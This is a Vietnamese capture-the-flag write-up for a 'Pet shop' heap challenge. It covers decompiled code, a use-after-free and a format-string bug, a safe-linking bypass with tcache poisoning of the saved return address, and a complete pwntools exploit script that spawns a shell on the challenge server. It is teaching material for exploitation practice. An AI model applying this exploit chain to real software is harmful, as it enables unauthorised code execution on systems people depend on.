# Pet shop
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+Ch] [rbp-4h]

  init(argc, argv, envp);
  puts("Welcome to pet shop");
  while ( 1 )
  {
    puts("1. Buy pet\n2. Sell pet\n3. Edit pet informations\n4. Exit\n");
    v4 = get_int();
    if ( v4 == 4 )
      break;
    if ( v4 > 4 )
      goto LABEL_13;
    if ( v4 == 3 )
    {
      edit_pet();
    }
    else
    {
      if ( v4 > 3 )
        goto LABEL_13;
      if ( v4 == 1 )
      {
        buy_pet();
      }
      else if ( v4 == 2 )
      {
        sell_pet();
      }
      else
      {
LABEL_13:
        puts("Invalid choie");
      }
    }
  }
  puts("Bye!");
  return 0;
}
int buy_pet()
{
  int i; // [rsp+Ch] [rbp-14h]
  signed int v2; // [rsp+10h] [rbp-10h]
  unsigned int v3; // [rsp+14h] [rbp-Ch]
  char *dest; // [rsp+18h] [rbp-8h]

  for ( i = 0; i <= 2; ++i )
  {
    printf("%d. %s\n", i + 1, (const char *)&pet_shop[16 * (__int64)i]);
    printf("Description: %s\n", (const char *)&pet_shop[16 * (__int64)i + 2] + 2);
    printf("Price: %u\n", dword_40FC[16 * (__int64)i]);
  }
  v2 = get_int() - 1;
  if ( (unsigned int)v2 <= 2 )
  {
    puts("Choose slot [0-1]:");
    v3 = get_int();
    if ( v3 < 2 )
    {
      dest = (char *)malloc(0x40u);
      strcpy(dest, (const char *)&pet_shop[16 * (__int64)v2]);
      strcpy(dest + 10, (const char *)&pet_shop[16 * (__int64)v2 + 2] + 2);
      *((_DWORD *)dest + 15) = (int)((double)dword_40FC[16 * (__int64)v2] * 0.5);
      pet_inventory[v3] = dest;
      return puts("Purchased sucessfully!");
    }
    else
    {
      puts("Invalid slot");
      return -1;
    }
  }
  else
  {
    puts("Invalid choice");
    return -1;
  }
}
int sell_pet()
{
  unsigned int v1; // [rsp+Ch] [rbp-4h]

  puts("Slot [0-1]: ");
  v1 = get_int();
  if ( v1 <= 1 && pet_inventory[v1] )
  {
    free((void *)pet_inventory[v1]);
    money += *(_DWORD *)(pet_inventory[v1] + 60LL);
    return puts("Sold! :((");
  }
  else
  {
    puts("Invalid slot");
    return -1;
  }
}
__int64 edit_pet()
{
  signed int v1; // [rsp+Ch] [rbp-4h]

  puts("Slot [0-1]: ");
  v1 = get_int();
  if ( (unsigned int)v1 <= 1 && *((_QWORD *)&pet_inventory + v1) )
  {
    printf("Current pet name: %s\n", *((const char **)&pet_inventory + v1));
    printf("Description: %s\n", (const char *)(*((_QWORD *)&pet_inventory + v1) + 10LL));
    puts("New pet name:");
    input_read(10, *((_QWORD *)&pet_inventory + v1));
    puts("New description:");
    input_read(48, *((_QWORD *)&pet_inventory + v1) + 10LL);
    printf("Your pet name changed to:");
    printf(*((const char **)&pet_inventory + v1));
    putchar(10);
    return 0;
  }
  else
  {
    puts("Invalid slot");
    return 0xFFFFFFFFLL;
  }
}
```
Code của bài cũng khá là dài nhưng lại có phần dễ hiểu chủ yếu xoay quanh việc mua mèo, bán mèo và chỉnh lại tên cũng như description của nó
## Bug
- Bug đầu tiên khá rõ ràng của bài đó chính là UAF (free chunk nhưng lại không xóa ptr).Ta có thể tận dụng bug này để thay đổi tên và description của pet dù đã bán nó đi rồi.

<img width="836" height="115" alt="image" src="https://github.com/user-attachments/assets/8a5dfc6c-ad1b-45ce-8eab-6c01781186c1" />


- Bug thứ 2 được giấu khá là kĩ mà thực sự ngỗi ngẫm rất lâu mình mới thấy được, đó chính là format string.

<img width="805" height="62" alt="image" src="https://github.com/user-attachments/assets/d90474ef-8d7d-40f5-93b8-898e15ae0fac" />


Nó gần như là lẫn vào trong đống code và fmstr này chỉ có 9 byte thôi. Tuy nhiên ta có thể dụng nó nhiều lần để leak gần như tất cả mọi thứ
## How to solve
Đầu tiên để fmstr và leak thì ta cần phải mua một con pet rồi edit nó, nhưng đến phần nhập tên thay vì nhập một cái tên như bình thường thì nhập vào %p để leak cụ thể là % bao nhiêu thì phải debug

<img width="561" height="68" alt="image" src="https://github.com/user-attachments/assets/e07141d5-3912-40bc-be7d-5deec0cd646f" />


Lần fmstr đầu tiên mình dùng để leak base và libc và lần thứ 2 mình để leak stack

<img width="573" height="36" alt="image" src="https://github.com/user-attachments/assets/e0d54587-2978-47c1-84e3-1e37d47dbbac" />


Leak được hết rồi thì giờ mình làm gì tiếp theo, ta thấy còn bug UAF ta chưa đụng vào và bây giờ vì đã có ropchain chỉ cần ghi nó vào saved rip là xong
- Trong cấu trúc của chunk ở tcache thì chunk nào free xong sẽ có 2 thông tin, 8 byte đầu sẽ là forward pointer (ptr trỏ đến chunk được free trước nó) tuy nhiên từ glibc 2.31 thay vì ghi thẳng forward ptr vào thì nó sẽ mã hóa cái đấy thành safelinking mà bài này là glibc 2.39
- Thông tin thứ 2 là 8 byte tiếp theo sẽ là một cái key được random ra và nó còn được lưu ở đầu của heap, công dụng là để chương trình nhận biết xem mình có free chunk này hay chưa tránh double free

<img width="1651" height="58" alt="image" src="https://github.com/user-attachments/assets/4d7b37ae-0591-40b0-884e-f4ee626c8854" />


Tuy nhiên vì có UAF nên ta có chỉ cần tính safelinking với forward ptr là saved rip sau đó đè lên safe linking hiện tại thì khi malloc chương trình sẽ malloc vào luôn saved rip. Lúc này ta chỉ cần ropchain của mình vào saved rip và cho nó chạy là xong
- Công thức tính safelinking:

    `safelinking = forward ptr ^ ( adr nơi lưu safelinking >> 12 ) `
- Trong đó adr nơi lưu safelinking chính là trên heap, ví dụ cụ thể:

<img width="2005" height="524" alt="image" src="https://github.com/user-attachments/assets/1ee1c8f2-498f-4a1f-9a78-f672e0eceed3" />


Trong bức ảnh này ta thấy chunk ...2f0 được free sau nên nó có sẽ forward ptr trỏ đến chunk ...2a0 và cách tính safelinking của nó sẽ như sau:

`safelinking = 0x55555555a2a0 ^ ( 0x55555555a2f0 >> 12) `

Vậy nên giờ ta sẽ leak heap mà ta thấy heap nó là cái tên của pet lun rồi nên chỉ cần vô chunk ...2a0 là nó sẽ in ra `địa chỉ heap >> 12`. Sau khi recv ta chỉ cần << 12 là nó sẽ ra heap base luôn

<img width="508" height="39" alt="image" src="https://github.com/user-attachments/assets/331b68c2-5236-4688-a024-2ccd55646e08" />


Leak được heap rồi thì giờ chỉ cần tính safelinking với forward ptr là saved rip và malloc vào đó

<img width="1054" height="44" alt="image" src="https://github.com/user-attachments/assets/133ca439-a4b2-4479-9d7f-eb41ee919dc2" />


Giờ thì nhập ropchain và getshell thôi

<img width="2560" height="1600" alt="image" src="https://github.com/user-attachments/assets/e5053c35-7296-4dd2-9bd6-1ed3de6190f6" />


## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./pet_shop_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36', 30014)
else:
    p = process(exe.path)
# GDB()
###           Leak base,libc              ###
sa(b'> ',b'1')
sa(b'> ',b'3')
sa(b'Choose slot [0-1]:',b'0')

sa(b'> ',b'3')
sa(b'Slot [0-1]:',b'0')
sa(b'> ',b'%6$p%13$p')
sa(b'> ',b'abcd')
ru(b'Your pet name changed to:')
base_leak=int(r(14),16)
print('base leak:',hex(base_leak))
libc_leak=int(r(14),16)
print('libc leak:',hex(libc_leak))
base=base_leak-0x3dd8
print('base:',hex(base))
libc.address=libc_leak-0x2a1ca
print('libc leak:',hex(libc.address))
###        Leak stack                ###
sa(b'> ',b'3')
sa(b'Slot [0-1]:',b'0')
sa(b'> ',b'%8$p')
sa(b'> ',b'abcd')
ru(b'Your pet name changed to:')
stack_leak=int(r(14),16)
print('stack leak:',hex(stack_leak))
savedrip=stack_leak-16
print('saved rip:',hex(savedrip))
##         Leak heap                ###
poprdi=libc.address+0x00000000000993d5
binsh=next(libc.search(b'/bin/sh'))
system=libc.sym['system']
ret=libc.address+0x0000000000028a92
sa(b'> ',b'1')
sa(b'> ',b'2')
sa(b'Choose slot [0-1]:',b'1')

sa(b'> ',b'2')
sa(b'Slot [0-1]:',b'1')

sa(b'> ',b'3')
sa(b'Slot [0-1]:',b'1')
ru(b'Current pet name: ')


heap=u64(r(5)+b'\0'*3)<<12
print('heap base:',hex(heap))
safelinking=savedrip ^((heap)>>12)
fake=heap>>12

sa(b'> ',p64(fake))
sa(b'> ',b'a')

sa(b'> ',b'2')
sa(b'Slot [0-1]:',b'0')

sa(b'> ',b'3')
sa(b'Slot [0-1]:',b'0')
sa(b'> ',p64(safelinking))
sa(b'> ',b'a')
input()
sa(b'> ',b'1')
sa(b'> ',b'2')
sa(b'Choose slot [0-1]:',b'1')

sa(b'> ',b'1')
sa(b'> ',b'2')
sa(b'Choose slot [0-1]:',b'0')
input()
sa(b'> ',b'3')
sa(b'Slot [0-1]:',b'0')
sa(b'> ',b'a')
sa(b'> ',b'a'*14+p64(poprdi)+p64(binsh)+p64(ret)+p64(system))

sa(b'> ',b'4')
# KCSC{https://www.facebook.com/share/p/151rvdCx1Gq/}
ia()

```
## Kinh nghiệm và bài học rút ra
Qua bài này thì em thấy mình nên cẩn trọng khi đọc code hơn vì dù là những dòng code rất chi bình thường nhưng không kĩ là bỏ qua mất lỗi. Em cũng đã phải ngồi rất lâu chỉ để thấy được cái format string
